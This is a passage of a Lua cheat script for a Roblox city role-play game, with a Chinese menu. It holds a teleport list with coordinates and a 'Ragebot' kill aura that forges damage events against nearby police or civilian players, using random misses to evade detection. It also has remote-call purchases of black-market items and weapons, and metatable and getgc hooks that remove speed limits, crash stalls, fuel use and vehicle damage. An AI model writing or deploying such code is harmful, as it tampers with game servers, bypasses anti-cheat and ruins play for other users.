        {n = "送货中心(美团外卖)", p = Vector3.new(4399.419434, 3.038999, 1609.455933), region = "大景"},
        {n = "大景卖车店", p = Vector3.new(3434.377441, 42.931786, 2687.997070), region = "大景"},
        {n = "莱斯维尔餐饮店", p = Vector3.new(753.757812, 3.039824, 998.132996), region = "莱斯维尔"},
        {n = "莱斯维尔服装店", p = Vector3.new(820.745117, 2.766988, 1047.445679), region = "莱斯维尔"},
        {n = "莱斯维尔自由广场", p = Vector3.new(926.523376, 2.630995, 865.764771), region = "莱斯维尔"},
        {n = "莱斯维尔码头(游艇)", p = Vector3.new(947.840210, -22.529087, 1216.085693), region = "莱斯维尔"},
        {n = "米尔顿左上加油站", p = Vector3.new(1145.635742, 2.630916, -864.273682), region = "米尔顿"},
        {n = "米尔顿右下加油站", p = Vector3.new(-1646.802734, 2.630164, 1812.894653), region = "米尔顿"},
        {n = "米尔顿上方加油站", p = Vector3.new(-900.701660, 2.630927, 1124.683105), region = "米尔顿"},
        {n = "米尔顿居民区", p = Vector3.new(-528.565552, 2.630996, 1331.981689), region = "米尔顿"},
        {n = "约克镇小银行", p = Vector3.new(-668.217224, 2.630995, -65.347839), region = "约克镇"},
        {n = "约克镇修车厂", p = Vector3.new(-407.163025, 3.076807, -6.098211), region = "约克镇"},
        {n = "约克镇枪店", p = Vector3.new(-323.869293, 3.037825, 37.149670), region = "约克镇"},
        {n = "约克镇重生点", p = Vector3.new(-219.560318, 3.039824, -85.725433), region = "约克镇"},
        {n = "约克镇当铺", p = Vector3.new(-168.513733, 3.039000, -106.926529), region = "约克镇"},
        {n = "约克镇卫星车", p = Vector3.new(-302.093567, 3.037825, -167.621017), region = "约克镇"},
        {n = "约克镇中心点", p = Vector3.new(-275.995209, 2.630996, -139.985352), region = "约克镇"},
        {n = "黑色市场", p = Vector3.new(1038.969849, -22.732950, 895.430237), region = "其他"},
        {n = "鱼夫码头", p = Vector3.new(-50.147552, -24.555279, 1462.145996), region = "其他"},
        {n = "农场", p = Vector3.new(-1268.339233, 2.572412, 2560.060303), region = "其他"},
        {n = "监狱门口", p = Vector3.new(-1697.931885, 2.630666, 1284.567383), region = "其他"},
        {n = "监狱广场", p = Vector3.new(-1600.602417, 2.631028, 1268.060059), region = "其他"},
        {n = "代尔山", p = Vector3.new(847.062988, 194.115753, -326.212708), region = "其他"},
        {n = "水帘洞(消星点)", p = Vector3.new(3040.956055, 109.688538, 2711.069336), region = "其他"},
        {n = "大桥", p = Vector3.new(949.014954, 25.215754, 2897.654785), region = "其他"},
        {n = "地图右下(消星点)", p = Vector3.new(-1651.385010, 2.414712, 3225.278320), region = "其他"},
        {n = "下部加油站", p = Vector3.new(2270.378174, 2.630927, 154.161484), region = "其他"},
        {n = "游戏厅", p = Vector3.new(2934.893799, 2.956458, 1693.660034), region = "其他"},
        {n = "高尔夫", p = Vector3.new(2280.767090, 3.037836, 1982.357300), region = "其他"},
        {n = "修船厂", p = Vector3.new(4096.405273, -30.401447, 2865.045166), region = "其他"},
        {n = "最近提款机", p = nil}
    }

    local locationNames = {}
    for _, data in ipairs(teleportData) do
        table.insert(locationNames, data.n)
    end

    local selectedLocation = locationNames[1] or "无"

    local function getObjPos(obj)
        if not obj then return nil end

        local part = obj:FindFirstChild("PrimaryPart")
            or obj:FindFirstChild("HumanoidRootPart")
            or obj:FindFirstChildWhichIsA("BasePart")

        if part and part.Position.Magnitude > 1 then
            return part.Position
        end

        local ok, pivot = pcall(function()
            return obj:GetPivot()
        end)
        if ok and pivot and pivot.Position.Magnitude > 1 then
            return pivot.Position
        end

        return nil
    end

    local function flyNearestATM()
        local character = game.Players.LocalPlayer.Character
        if not character then return end
        local rootPart = character:FindFirstChild("HumanoidRootPart")
        if not rootPart then return end
        local myPos = rootPart.Position

        local interactive = workspace:FindFirstChild("World")
        if interactive then
            interactive = interactive:FindFirstChild("Interactive")
        end
        if not interactive then return end

        local nearestATM, nearestPos, nearestDist = nil, nil, math.huge

        for _, obj in ipairs(interactive:GetChildren()) do
            if obj.Name == "ATM" and obj:IsA("Model") then
                local pos = getObjPos(obj)
                if pos then
                    local dist = (pos - myPos).Magnitude
                    if dist < nearestDist then
                        nearestDist = dist
                        nearestATM = obj
                        nearestPos = pos
                    end
                end
            end
        end

        if nearestATM and nearestPos then
            local part = nearestATM:FindFirstChild("PrimaryPart")
                or nearestATM:FindFirstChildWhichIsA("BasePart")
            if part then
                _G.FlyTo(part.Position + part.CFrame.LookVector * 3)
            else
                _G.FlyTo(nearestPos)
            end
        end
    end

    safe("w",function() return sec_T15:AddDropdown{Name="选择传送地点",Options=locationNames,Default=selectedLocation,Multi=false,Callback=function(name) selectedLocation = name end} end)
    safe("w",function() return sec_T15:AddButton{"传送到选定地点","",function()
            if not selectedLocation or selectedLocation == "无" then return end
            if selectedLocation == "最近提款机" then
                flyNearestATM()
            else
                for _, data in ipairs(teleportData) do
                    if data.n == selectedLocation then
                        _G.FlyTo(data.p)
                        break
                    end
                end
            end
    end} end)
end)

end
do
    local tab_T16 = safe("tab",function() return Window:AddTab{"Ragebot","grid"} end)
    local sec_T16 = tab_T16 and safe("sec",function() return tab_T16:AddSection("Ragebot") end)
    local RageTab = sec_T16 or ({})
local RageConfig = {
    enabled = false,
    range = 15,
    interval = 0.45,
    bodyPart = "Head",
    jobCheck =false,
    wallCheck = false,
    aliveCheck = false,
    requireTool = false,
    combatCheck = false,
    policeLock = false,
    civilianLock = false,
    beam = false,
    damageFactor = 1.0,
    headChance = 0.7,
    missChance = 0.15,
    jitter = 0.15,
    turnBefore = true,
    oneTarget = true,
    _last = 0,
    _gap = 0.45,
    _kills = 0,
    _hits = 0,
}
local RageBodyParts = {
    ["头部"] = "Head",
    ["躯干"] = "Torso",
    ["左臂"] = "LeftArm",
    ["右臂"] = "RightArm",
    ["左腿"] = "LeftLeg",
    ["右腿"] = "RightLeg",
}

local function RageIsTargetAllowed(player)
    if not player then return false end
    if RageConfig.policeLock then
        local team = player.Team
        if not team then return false end
        return team.Name == "Police"
    end

    if RageConfig.civilianLock then
        local team = player.Team
        if not team then return false end
        return team.Name == "Civilian"
    end

    return true
end

local function RageIsPlayerInCombat(player)
    if not player or player == lp then return false end
    if not RageConfig.combatCheck then return true end
    if player:GetAttribute("CombatMode") then
        return true
    end
    if player:GetAttribute("Pursuit") then
        return true
    end
    return false
end

local function RageCreateBeam(startPos, endPos)
    local part1 = Instance.new("Part")
    part1.Anchored = true
    part1.CanCollide = false
    part1.Transparency = 1
    part1.Size = Vector3.new(0.1, 0.1, 0.1)
    part1.Position = startPos
    part1.Parent = workspace
    local part2 = Instance.new("Part")
    part2.Anchored = true
    part2.CanCollide = false
    part2.Transparency = 1
    part2.Size = Vector3.new(0.1, 0.1, 0.1)
    part2.Position = endPos
    part2.Parent = workspace
    local att1 = Instance.new("Attachment")
    att1.Parent = part1
    local att2 = Instance.new("Attachment")
    att2.Parent = part2
    local beam1 = Instance.new("Beam")
    beam1.Color = ColorSequence.new(Color3.fromRGB(0, 0, 0))
    beam1.Transparency = NumberSequence.new(0)
    beam1.Width0 = 0.25
    beam1.Width1 = 0.25
    beam1.Texture = "rbxassetid://7136858729"
    beam1.TextureSpeed = 0.8
    beam1.Attachment0 = att1
    beam1.Attachment1 = att2
    beam1.Parent = part1
    local beam2 = Instance.new("Beam")
    beam2.Color = ColorSequence.new(Color3.fromRGB(180, 200, 255))
    beam2.Transparency = NumberSequence.new(0.4)
    beam2.Width0 = 0.12
    beam2.Width1 = 0.12
    beam2.Texture = "rbxassetid://7136858729"
    beam2.TextureSpeed = 1.2
    beam2.Attachment0 = att1
    beam2.Attachment1 = att2
    beam2.Parent = part1
    task.delay(math.random(5, 15) / 10, function()
        pcall(function() part1:Destroy() end)
        pcall(function() part2:Destroy() end)
    end)
end

local RageAlgorithms
local function RageGetAlgorithms()
    if RageAlgorithms then return RageAlgorithms end
    pcall(function()
        local mods = rs:FindFirstChild(S_MODS)
        local a = mods and mods:FindFirstChild("Algorithms")
        if a then RageAlgorithms = require(a) end
    end)
    return RageAlgorithms
end

local function RageGetWeapon()
    local ch = lp.Character
    if not ch then return nil, nil end
    local tool = ch:FindFirstChildOfClass("Tool")
    if not tool then return nil, nil end
    local A = RageGetAlgorithms()
    if not A then return nil, tool end
    local item
    pcall(function()
        local team = lp.Team and lp.Team.Name
        local list = team and A.availableItems and A.availableItems[team]
        if list then item = list[tool.Name] end
        if not item and A.availableItems then
            for _, v in pairs(A.availableItems) do
                if type(v) == "table" and v[tool.Name] then
                    item = v[tool.Name]
                    break
                end
            end
        end
    end)
    if not item then return nil, tool end
    local cfg
    pcall(function()
        local c = item:FindFirstChild("Config")
        if c then cfg = require(c) end
    end)
    return cfg, tool
end

local function RageCanCombat(target)
    local A = RageGetAlgorithms()
    if not A then return false end
    local ok, res = pcall(A.canCombat, A, lp, target, true)
    if not ok then return false end
    return res == true
end

local function RageKillAuraAttack()
    if not RageConfig.enabled then return end
    local _, _, myRoot = gc(lp)
    if not myRoot then return end
    local now = tick()
    if now - RageConfig._last < RageConfig._gap then return end
    local cfg, tool = RageGetWeapon()
    if RageConfig.requireTool and not tool then return end
    if cfg and cfg.DAMAGE and cfg.DAMAGE <= 0 then return end
    local myPos = myRoot.Position
    local range = RageConfig.range
    local myJob = GetPlayerJob(lp)
    local best, bestDist = nil, math.huge
    for _, p in ipairs(plrs:GetPlayers()) do
        if p == lp then continue end
        if not RageIsTargetAllowed(p) then continue end
        if RageConfig.aliveCheck and not IsAlive(p) then continue end
        local targetChar, targetHu, targetRoot = gc(p)
        if not targetChar or not targetRoot then continue end
        if targetHu.Health <= 0 then continue end
        if RageConfig.combatCheck and not RageCanCombat(p) then continue end
        if RageConfig.jobCheck then
            local targetJob = GetPlayerJob(p)
            if targetJob == myJob then continue end
        end
        local dist = (targetRoot.Position - myPos).Magnitude
        if dist > range then continue end
        if RageConfig.wallCheck then
            local head = targetChar:FindFirstChild("Head")
            if head and not CheckWall(p, head) then continue end
        end
        if dist < bestDist then
            best, bestDist = p, dist
        end
    end
    if not best then return end
    local tChar, tHu, tRoot = gc(best)
    if not tRoot then return end
    local aimPos = tRoot.Position
    if RageConfig.turnBefore then
        pcall(function()
            myRoot.CFrame = CFrame.lookAt(myPos, Vector3.new(aimPos.X, myPos.Y, aimPos.Z))
        end)
    end
    local rate = RageConfig.interval
    if cfg and cfg.RPM and cfg.RPM > 0 then
        rate = math.max(0.12, (60 / cfg.RPM) * 1.5)
    end
    RageConfig._last = now
    RageConfig._gap = rate + (math.random() * RageConfig.jitter)
    if math.random() < RageConfig.missChance then return end
    local part = "Torso"
    local factor = 1.0
    if math.random() < RageConfig.headChance then
        part = "Head"
        factor = 1.5
    end
    local origin = myPos
    local handle = tool:FindFirstChild("Handle")
    if handle then origin = handle.Position end
    local dir = aimPos - origin
    if dir.Magnitude < 0.01 then return end
    pcall(function()
        if pe then
            pe:FireServer("damage", {
                bodyParts = {{part, 1}},
                shotCode = {origin, dir.Unit},
                pos = aimPos,
                target = best,
                damageFactor = factor,
                bulletProofTool = false
            })
            RageConfig._hits = RageConfig._hits + 1
            if RageConfig.beam then RageCreateBeam(origin, aimPos) end
        end
    end)
end
task.spawn(function()
    while true do
        task.wait(0.1)
        if RageConfig.enabled then pcall(RageKillAuraAttack) end
    end
end)

safe("w",function() return sec_T16:AddToggle{"Ragebot",false,function(state)
    RageConfig.enabled = state
    WindUI:Notify({Title="Ragebot", Content=state and "已开启" or "已关闭", Duration=2})
end} end)
safe("w",function() return sec_T16:AddSlider{"攻击距离(≤20最安全)",5,60,15,function(val) RageConfig.range = val end} end)
safe("w",function() return sec_T16:AddSlider{"攻击间隔(≥0.35最安全)",0.25,1.5,0.45,function(val) RageConfig.interval = val end} end)
safe("w",function() return sec_T16:AddDropdown{Name="攻击部位",Options={"头部","躯干","左臂","右臂","左腿","右腿"},Default="头部",Multi=false,Callback=function(val) RageConfig.bodyPart = RageBodyParts[val] or "Head" end} end)
safe("w",function() return sec_T16:AddToggle{"职业检测",false,function(state) RageConfig.jobCheck = state end} end)
safe("w",function() return sec_T16:AddToggle{"墙壁检测",false,function(state) RageConfig.wallCheck = state end} end)
safe("w",function() return sec_T16:AddToggle{"活体检测",false,function(state) RageConfig.aliveCheck = state end} end)
safe("w",function() return sec_T16:AddToggle{"战斗状态检测",false,function(state) RageConfig.combatCheck = state end} end)
safe("w",function() return sec_T16:AddToggle{"锁定警察",false,function(state)
    RageConfig.policeLock = state
    if state then RageConfig.civilianLock = false end
end} end)
safe("w",function() return sec_T16:AddToggle{"锁定平民",false,function(state)
    RageConfig.civilianLock = state
    if state then RageConfig.policeLock = false end
end} end)
safe("w",function() return sec_T16:AddToggle{"弹道显示",false,function(state) RageConfig.beam = state end} end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)
safe("w",function() return   end)

end
do
    local tab_T17 = safe("tab",function() return Window:AddTab{"商店","grid"} end)
    local sec_T17 = tab_T17 and safe("sec",function() return tab_T17:AddSection("商店") end)
    local ShopTab = sec_T17 or ({})
    safe("w",function() return   end)
    safe("w",function() return sec_T17:AddDropdown{Name="黑市物品 (多选)",Options={"解密电路","撬锁装置","入侵工具","C4","绿色USB","工作人员涂鸦"},Default={},Multi=false,Callback=function(selected) end} end)
    safe("w",function() return sec_T17:AddButton{"购买选中黑市物品","",function()
        local selected = BlackMarketDropdown.Value
        if not selected or #selected == 0 then return end
        local itemMap = {
            ["解密电路"] = {folder="1", name="Decryption Circuit"},
            ["撬锁装置"] = {folder="2", name="Lockpick Device"},
            ["入侵工具"] = {folder="3", name="Hacking Tool"},
            ["C4"] = {folder="4", name="C4"},
            ["绿色USB"] = {folder="5", name="Green USB"},
            ["工作人员涂鸦"] = {folder="8", name="Crew Graffiti"},
        }
        for _, itemName in ipairs(selected) do
            local info = itemMap[itemName]
            if info then
                local targetFolder = rs.Stuff["Black Market"]:FindFirstChild(info.folder)
                local targetItem   = targetFolder and targetFolder:FindFirstChild(info.name)
                if targetItem and pf then
                    pf:InvokeServer("purchase", { isRestaurant = false, item = targetItem })
                    task.wait(0.5)
                end
            end
        end
    end} end)
    safe("w",function() return   end)
    local Weapons = {
        {Name="刀 (Knife)", Folder="1", Child="Knife"},
        {Name="战斧 (Battle Axe)", Folder="2", Child="Battle Axe"},
        {Name="蝙蝠 (Bat)", Folder="3", Child="Bat"},
        {Name="Glock 17", Folder="5", Child="Glock 17"},
        {Name="M19", Folder="6", Child="M19"},
        {Name="死神44 (Deagle 44)", Folder="7", Child="Deagle 44"},
        {Name="MAC-11", Folder="8", Child="MAC-11"},
        {Name="MP5", Folder="9", Child="MP5"},
        {Name="P90", Folder="10", Child="P90"},
        {Name="盖利尔 (Galil)", Folder="11", Child="Galil"},
        {Name="FAMAS步枪", Folder="12", Child="Famas"},
        {Name="SLR36C", Folder="13", Child="SLR36C"},
        {Name="截断 (Sawed-Off)", Folder="14", Child="Sawed-Off"},
        {Name="MPX", Folder="15", Child="MPX"},
        {Name="M4A1", Folder="16", Child="M4A1"},
        {Name="ACC Honey Badger", Folder="17", Child="ACC Honey Badger"},
        {Name="AK-47", Folder="18", Child="AK-47"},
    }
    local weaponNames = {}
    for _, w in ipairs(Weapons) do table.insert(weaponNames, w.Name) end
    safe("w",function() return sec_T17:AddDropdown{Name="武器 (多选)",Options=weaponNames,Default={},Multi=false,Callback=function(selected) end} end)
    safe("w",function() return sec_T17:AddButton{"购买选中武器","",function()
        local selected = WeaponDropdown.Value
        if not selected or #selected == 0 then return end
        for _, selectedName in ipairs(selected) do
            local weaponData = nil
            for _, w in ipairs(Weapons) do
                if w.Name == selectedName then weaponData = w; break end
            end
            if weaponData then
                local folder = rs.Stuff.Weapons:FindFirstChild(weaponData.Folder)
                if folder then
                    local itemPath = folder:FindFirstChild(weaponData.Child)
                    if itemPath and pf then
                        pf:InvokeServer("purchase", { isRestaurant = false, item = itemPath })
                        task.wait(0.5)
                    end
                end
            end
        end
    end} end)
end
do
local tab_T18 = safe("tab",function() return Window:AddTab{"防护","grid"} end)
local sec_T18 = tab_T18 and safe("sec",function() return tab_T18:AddSection("防护") end)
local GuardTab = sec_T18 or ({})
safe("w",function() return   end)

run = function(func) func() end
run(function()
    local clearCollisionsEnabled    = false
    local clearCollisionsChildAdded = nil
    local vehiclesFolder            = workspace.Gameplay:FindFirstChild("Vehicles")
    safe("w",function() return sec_T18:AddToggle{"清除附近车辆碰撞",false,function(state)
            clearCollisionsEnabled = state
            if state then
                if not vehiclesFolder then
                    clearCollisionsEnabled = false
                    return
                end

                local function ClearCollisions(vehicle)
                    if not vehicle or not vehicle:IsA("Model") then return end
                    local collisions = vehicle:FindFirstChild("Collisions")
                    if collisions then
                        for _, obj in ipairs(collisions:GetChildren()) do
                            obj:Destroy()
                        end
                    end
                end

                for _, vehicle in ipairs(vehiclesFolder:GetChildren()) do
                    ClearCollisions(vehicle)
                end

                clearCollisionsChildAdded = vehiclesFolder.ChildAdded:Connect(function(newVehicle)
                    task.wait(0.5)
                    if clearCollisionsEnabled then
                        ClearCollisions(newVehicle)
                    end
                end)
            else
                if clearCollisionsChildAdded then
                    clearCollisionsChildAdded:Disconnect()
                    clearCollisionsChildAdded = nil
                end
            end
    end} end)
end)

run = function(func) func() end
run(function()
    local speedLimitEnabled = false
    local oldSpeed          = {}

    local function SetupHook()
        local mt          = getrawmetatable(game)
        local oldNamecall = mt.__namecall
        setreadonly(mt, false)
        mt.__namecall = newcclosure(function(self, ...)
            local method = getnamecallmethod()
            local args   = {...}
            if method == "FindFirstChild" and self and self.Name == "Config" then
                local result = oldNamecall(self, ...)
                if speedLimitEnabled and result then
                    if result.Name == "MaxSpeed" or result.Name == "CurMaxSpeed" then
                        if not oldSpeed[result] then
                            oldSpeed[result] = result.Value
                        end
                        result.Value = 9999999
                    end
                end
                return result
            end

            return oldNamecall(self, ...)
        end)

        setreadonly(mt, true)
    end

    SetupHook()
    safe("w",function() return sec_T18:AddToggle{"关闭速度限制",false,function(state)
            speedLimitEnabled = state
            if not state then
                for obj, val in pairs(oldSpeed) do
                    pcall(function() obj.Value = val end)
                end
                oldSpeed = {}
            end
    end} end)
end)

run = function(func) func() end
run(function()
    local speedLimitEnabled = false
    local oldGetSpeedLimit  = nil

    local function SetupHook()
        local Algorithms = require(game.ReplicatedStorage.Modules.Algorithms)
        oldGetSpeedLimit = Algorithms.getSpeedLimitAtPos
        Algorithms.getSpeedLimitAtPos = function(...)
            if speedLimitEnabled then
                return 9999
            end
            return oldGetSpeedLimit(...)
        end
    end

    SetupHook()
    safe("w",function() return sec_T18:AddToggle{"拦截路段限速",false,function(state)
            speedLimitEnabled = state
        end} end)
end)

run = function(func) func() end
run(function()
    local vehicleDurabilityEnabled        = false
    local vehicleDurabilityConnections    = {}
    local vehicleDurabilityChildAdded     = nil
    local vehicleDurabilityOriginalValues = {}

    local function SetupMetatableHook()
        local mt          = getrawmetatable(game)
        local oldNamecall = mt.__namecall
        setreadonly(mt, false)
        mt.__namecall = newcclosure(function(self, ...)
            local method = getnamecallmethod()
            local args   = {...}
            if method == "FireServer" and tostring(self) == "PlayerEvent" then
                if args[1] == "vehicle" then
                    if args[2] == "collision" then
                        if vehicleDurabilityEnabled then
                            return
                        end
                    end
                end
            end

            return oldNamecall(self, ...)
        end)

        setreadonly(mt, true)
    end

    SetupMetatableHook()

    local function GetVehiclesFolder()
        return workspace.Gameplay:FindFirstChild("Vehicles")
    end

    local function LockDurability(vehicle)
        local config = vehicle:FindFirstChild("Config")
        if config then
            local durability = config:FindFirstChild("Durability")
            if durability and durability:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues[vehicle] then
                    vehicleDurabilityOriginalValues[vehicle] = durability.Value
                end
                durability.Value = 100
                local conn = durability.Changed:Connect(function()
                    if vehicleDurabilityEnabled and durability.Value < 100 then
                        durability.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end

            local cleanliness = config:FindFirstChild("Cleanliness")
            if cleanliness and cleanliness:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues["Cleanliness_" .. tostring(vehicle)] then
                    vehicleDurabilityOriginalValues["Cleanliness_" .. tostring(vehicle)] = cleanliness.Value
                end
                cleanliness.Value = 100
                local conn = cleanliness.Changed:Connect(function()
                    if vehicleDurabilityEnabled and cleanliness.Value < 100 then
                        cleanliness.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end

            local cleanlinessDirt = config:FindFirstChild("CleanlinessDirt")
            if cleanlinessDirt and cleanlinessDirt:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues["CleanlinessDirt_" .. tostring(vehicle)] then
                    vehicleDurabilityOriginalValues["CleanlinessDirt_" .. tostring(vehicle)] = cleanlinessDirt.Value
                end
                cleanlinessDirt.Value = 100
                local conn = cleanlinessDirt.Changed:Connect(function()
                    if vehicleDurabilityEnabled and cleanlinessDirt.Value < 100 then
                        cleanlinessDirt.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end

            local cleanlinessSnow = config:FindFirstChild("CleanlinessSnow")
            if cleanlinessSnow and cleanlinessSnow:IsA("ValueBase") then
                if not vehicleDurabilityOriginalValues["CleanlinessSnow_" .. tostring(vehicle)] then
                    vehicleDurabilityOriginalValues["CleanlinessSnow_" .. tostring(vehicle)] = cleanlinessSnow.Value
                end
                cleanlinessSnow.Value = 100
                local conn = cleanlinessSnow.Changed:Connect(function()
                    if vehicleDurabilityEnabled and cleanlinessSnow.Value < 100 then
                        cleanlinessSnow.Value = 100
                    end
                end)
                table.insert(vehicleDurabilityConnections, conn)
            end
        end
    end

    local function RestoreDurability(vehicle)
        pcall(function()
            local config = vehicle:FindFirstChild("Config")
            if config then
                local durability = config:FindFirstChild("Durability")
                if durability and durability:IsA("ValueBase") then
                    durability.Value = vehicleDurabilityOriginalValues[vehicle] or 100
                end

                local cleanliness = config:FindFirstChild("Cleanliness")
                if cleanliness and cleanliness:IsA("ValueBase") then
                    cleanliness.Value = vehicleDurabilityOriginalValues["Cleanliness_" .. tostring(vehicle)] or 100
                end

                local cleanlinessDirt = config:FindFirstChild("CleanlinessDirt")
                if cleanlinessDirt and cleanlinessDirt:IsA("ValueBase") then
                    cleanlinessDirt.Value = vehicleDurabilityOriginalValues["CleanlinessDirt_" .. tostring(vehicle)] or 100
                end

                local cleanlinessSnow = config:FindFirstChild("CleanlinessSnow")
                if cleanlinessSnow and cleanlinessSnow:IsA("ValueBase") then
                    cleanlinessSnow.Value = vehicleDurabilityOriginalValues["CleanlinessSnow_" .. tostring(vehicle)] or 100
                end
            end
        end)
    end

    safe("w",function() return sec_T18:AddToggle{"无限耐久",false,function(state)
            vehicleDurabilityEnabled = state
            local VehiclesFolder = GetVehiclesFolder()
            if not VehiclesFolder then return end
            if state then
                for _, vehicle in ipairs(VehiclesFolder:GetChildren()) do
                    LockDurability(vehicle)
                end

                vehicleDurabilityChildAdded = VehiclesFolder.ChildAdded:Connect(function(newVehicle)
                    task.wait(0.3)
                    if vehicleDurabilityEnabled then
                        LockDurability(newVehicle)
                    end
                end)
            else
                if vehicleDurabilityChildAdded then
                    vehicleDurabilityChildAdded:Disconnect()
                    vehicleDurabilityChildAdded = nil
                end

                for _, conn in ipairs(vehicleDurabilityConnections) do
                    pcall(function() conn:Disconnect() end)
                end
                vehicleDurabilityConnections = {}
                for vehicle, _ in pairs(vehicleDurabilityOriginalValues) do
                    RestoreDurability(vehicle)
                end
                vehicleDurabilityOriginalValues = {}
            end
    end} end)
end)

run = function(func) func() end
run(function()
    local fuelLockEnabled     = false
    local fuelLockConnections = {}
    local fuelLockChildAdded  = nil
    local fuelOriginalValues  = {}
    safe("w",function() return sec_T18:AddToggle{"无限燃油",fuelLockEnabled,function(state)
            fuelLockEnabled = state
            local VehiclesFolder = ws.Gameplay:FindFirstChild("Vehicles")
            if not VehiclesFolder then return end
            if state then

                local function lockFuel(vehicle)
                    local config = vehicle:FindFirstChild("Config")
                    if config then
                        local fuel = config:FindFirstChild("Fuel")
                        if fuel and fuel:IsA("ValueBase") then
                            if not fuelOriginalValues[vehicle] then
                                fuelOriginalValues[vehicle] = fuel.Value
                            end
                            fuel.Value = 14
                            local conn = fuel.Changed:Connect(function()
                                if fuelLockEnabled and fuel.Value < 14 then
                                    fuel.Value = 14
                                end
                            end)
                            table.insert(fuelLockConnections, conn)
                        end
                    end
                end

                for _, vehicle in ipairs(VehiclesFolder:GetChildren()) do
                    lockFuel(vehicle)
                end

                fuelLockChildAdded = VehiclesFolder.ChildAdded:Connect(function(newVehicle)
                    task.wait(0.3)
                    if fuelLockEnabled then
                        lockFuel(newVehicle)
                    end
                end)
            else
                if fuelLockChildAdded then
                    fuelLockChildAdded:Disconnect()
                    fuelLockChildAdded = nil
                end
                for _, conn in ipairs(fuelLockConnections) do
                    pcall(function()
                        conn:Disconnect()
                    end)
                end
                fuelLockConnections = {}
                for vehicle, originalValue in pairs(fuelOriginalValues) do
                    pcall(function()
                        local config = vehicle:FindFirstChild("Config")
                        if config then
                            local fuel = config:FindFirstChild("Fuel")
                            if fuel and fuel:IsA("ValueBase") then
                                fuel.Value = originalValue
                            end
                        end
                    end)
                end
                fuelOriginalValues = {}
            end
    end} end)
end)
    safe("w",function() return   end)
run = function(func) func() end
run(function()
    local antiCollisionStallEnabled = false
    local gameRulesTable = nil
    local originalStallSpeed = nil

    local function findGameRules()
        if gameRulesTable then return end
        for _, v in pairs(getgc(true)) do
            if type(v) == "table"
                and rawget(v, "vehicleCrashStallsSpeedMph")
                and rawget(v, "velocityToMph")
                and rawget(v, "vehicleCrashSpeedMph") then
                gameRulesTable = v
                originalStallSpeed = rawget(v, "vehicleCrashStallsSpeedMph")
                if antiCollisionStallEnabled then
                    rawset(v, "vehicleCrashStallsSpeedMph", 999999)
                end
                break
            end
        end
    end

    findGameRules()

    safe("w",function() return sec_T18:AddToggle{"防碰撞熄火",false,function(state)
            antiCollisionStallEnabled = state
            if not gameRulesTable then
                findGameRules()
            end
            if not gameRulesTable then return end
            if state then
                rawset(gameRulesTable, "vehicleCrashStallsSpeedMph", 999999)
            else
                rawset(gameRulesTable, "vehicleCrashStallsSpeedMph", originalStallSpeed or 45)
            end
        end} end)

    task.spawn(function()
        while true do
            task.wait(1)
            if antiCollisionStallEnabled then
                if not gameRulesTable then
                    findGameRules()
                else
                    if rawget(gameRulesTable, "vehicleCrashStallsSpeedMph") ~= 999999 then
                        rawset(gameRulesTable, "vehicleCrashStallsSpeedMph", 999999)
                    end
                end
            end
        end
    end)
end)

local run = function(func) func() end

run(function()
    local accelValue = 30
    local accelEnabled = false

    safe("w",function() return sec_T18:AddSlider{"自定义车辆加速",5,100,30,function(value)
            accelValue = value
        end} end)

    safe("w",function() return sec_T18:AddToggle{"启用车辆加速",false,function(state)
            accelEnabled = state
        end} end)

    local function applyAcceleration()
        local vehicles = workspace:FindFirstChild("Gameplay")
        if not vehicles then return end

        vehicles = vehicles:FindFirstChild("Vehicles")
        if not vehicles then return end

        for _, vehicle in pairs(vehicles:GetChildren()) do
            if vehicle:IsA("Model") then
                local config = vehicle:FindFirstChild("Config")
                if config then
                    local success, data = pcall(require, config)
                    if success and type(data) == "table" then
                        if rawget(data, "ACCELERATION") then
                            rawset(data, "ACCELERATION", accelEnabled and accelValue or 1)
                        end
                    end
                end
            end
        end
    end

    task.spawn(function()
        while true do
            task.wait(1)
            if accelEnabled then
                applyAcceleration()
            end
        end
    end)
end)
run = function(func) func() end
run(function()
    local RunService = game:GetService("RunService")
    local VELOCITY_TO_MPH = 0.7

    local targetMph = 163
    local speedEnabled = false
    local vehicleModule = nil
    local configSpeed = targetMph
    local maxSpeedValue = targetMph / VELOCITY_TO_MPH

    local function findVehicleModule()
        if vehicleModule then return end
        for _, v in pairs(getgc(true)) do
            if type(v) == "table"
                and rawget(v, "startVehicle")
                and rawget(v, "maxSpeed")
                and rawget(v, "absSpeed")
                and rawget(v, "gearChange") then
                vehicleModule = v
                break
            end
        end
    end

    findVehicleModule()

    safe("w",function() return sec_T18:AddSlider{"自定义速度上限",80,1000,163,function(value)
            targetMph = value
            maxSpeedValue = targetMph / VELOCITY_TO_MPH
            configSpeed = targetMph
        end} end)

    safe("w",function() return sec_T18:AddToggle{"启用速度上限",false,function(state)
            speedEnabled = state
            if state then
                findVehicleModule()
                if vehicleModule then
                    rawset(vehicleModule, "maxSpeed", maxSpeedValue)
                    local gc = rawget(vehicleModule, "gearChange")
                    if type(gc) == "table" and #gc > 1 then
                        local n = #gc
                        for i = 2, n do
                            gc[i] = ((i - 1) / (n - 1)) * maxSpeedValue
                        end
                    end
                end
            end
    end} end)

    RunService.Heartbeat:Connect(function()
        if not speedEnabled then return end
        if not vehicleModule then
            findVehicleModule()
            return
        end
        if rawget(vehicleModule, "maxSpeed") ~= maxSpeedValue then
            rawset(vehicleModule, "maxSpeed", maxSpeedValue)
            local gc = rawget(vehicleModule, "gearChange")
            if type(gc) == "table" and #gc > 1 then
                local n = #gc
                for i = 2, n do
                    gc[i] = ((i - 1) / (n - 1)) * maxSpeedValue
                end
            end
        end
    end)

    task.spawn(function()
        while true do
            task.wait(1)
            if speedEnabled then
                for _, v in pairs(getgc(true)) do
                    if type(v) == "table"
                        and rawget(v, "MAX_SPEED")
                        and rawget(v, "ACCELERATION")
                        and rawget(v, "MAX_FUEL") then
                        rawset(v, "MAX_SPEED", configSpeed)
                    end
                end
            end
        end
    end)
end)
    safe("w",function() return   end)
run = function(func) func() end
run(function()
    local trafficLightEnabled    = false
    local trafficLightConnection = nil
    safe("w",function() return sec_T18:AddToggle{"防红绿灯",trafficLightEnabled,function(state)
            trafficLightEnabled = state
